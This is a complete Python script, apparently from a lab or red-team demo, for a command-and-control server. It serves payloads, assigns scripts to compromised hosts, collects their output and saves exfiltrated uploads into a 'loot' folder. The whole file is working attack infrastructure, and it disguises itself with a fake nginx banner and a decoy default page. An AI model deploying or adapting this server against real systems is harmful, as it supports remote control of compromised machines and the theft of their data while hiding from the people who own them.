#!/usr/bin/env python3
# Fake C2 for the demo (runs on ext-host). Serves payloads, hands out tasks, accepts uploads.
# GET  /p/<file>          -> payload from ./www
# GET  /t/<host>          -> current task for host ("#id:N\n<script>") or empty
# POST /r/<host>          -> task output (logged)
# PUT  /u/<name>          -> exfil upload (stored in ./loot)
import http.server, os, sys, time
BASE = os.path.dirname(os.path.abspath(__file__))
WWW, TASKS, LOOT = (os.path.join(BASE, d) for d in ("www", "tasks", "loot"))
for d in (WWW, TASKS, LOOT): os.makedirs(d, exist_ok=True)
class H(http.server.BaseHTTPRequestHandler):
    server_version = "nginx/1.24.0"; sys_version = ""
    def _send(self, code, body=b"", ctype="application/octet-stream"):
        self.send_response(code); self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
    def do_GET(self):
        parts = self.path.split("?")[0].strip("/").split("/", 1)
        if len(parts) == 2 and parts[0] == "p":
            f = os.path.join(WWW, os.path.basename(parts[1]))
            return self._send(200, open(f, "rb").read()) if os.path.isfile(f) else self._send(404)
        if len(parts) == 2 and parts[0] == "t":
            f = os.path.join(TASKS, os.path.basename(parts[1]))
            return self._send(200, open(f, "rb").read() if os.path.isfile(f) else b"", "text/plain")
        self._send(200, b"<html><body>It works!</body></html>", "text/html")
    def _body(self):
        n = int(self.headers.get("Content-Length") or 0); return self.rfile.read(n) if n else b""
    def do_POST(self):
        b = self._body(); print(f"[{time.strftime('%T')}] RESULT {self.path} {len(b)}B\n{b[:2000].decode(errors='replace')}", flush=True); self._send(200, b"ok")
    def do_PUT(self):
        b = self._body(); name = os.path.basename(self.path) or "blob"
        open(os.path.join(LOOT, name), "wb").write(b); print(f"[{time.strftime('%T')}] EXFIL {name} {len(b)}B", flush=True); self._send(201, b"ok")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", int(sys.argv[1]) if len(sys.argv) > 1 else 8080), H).serve_forever()
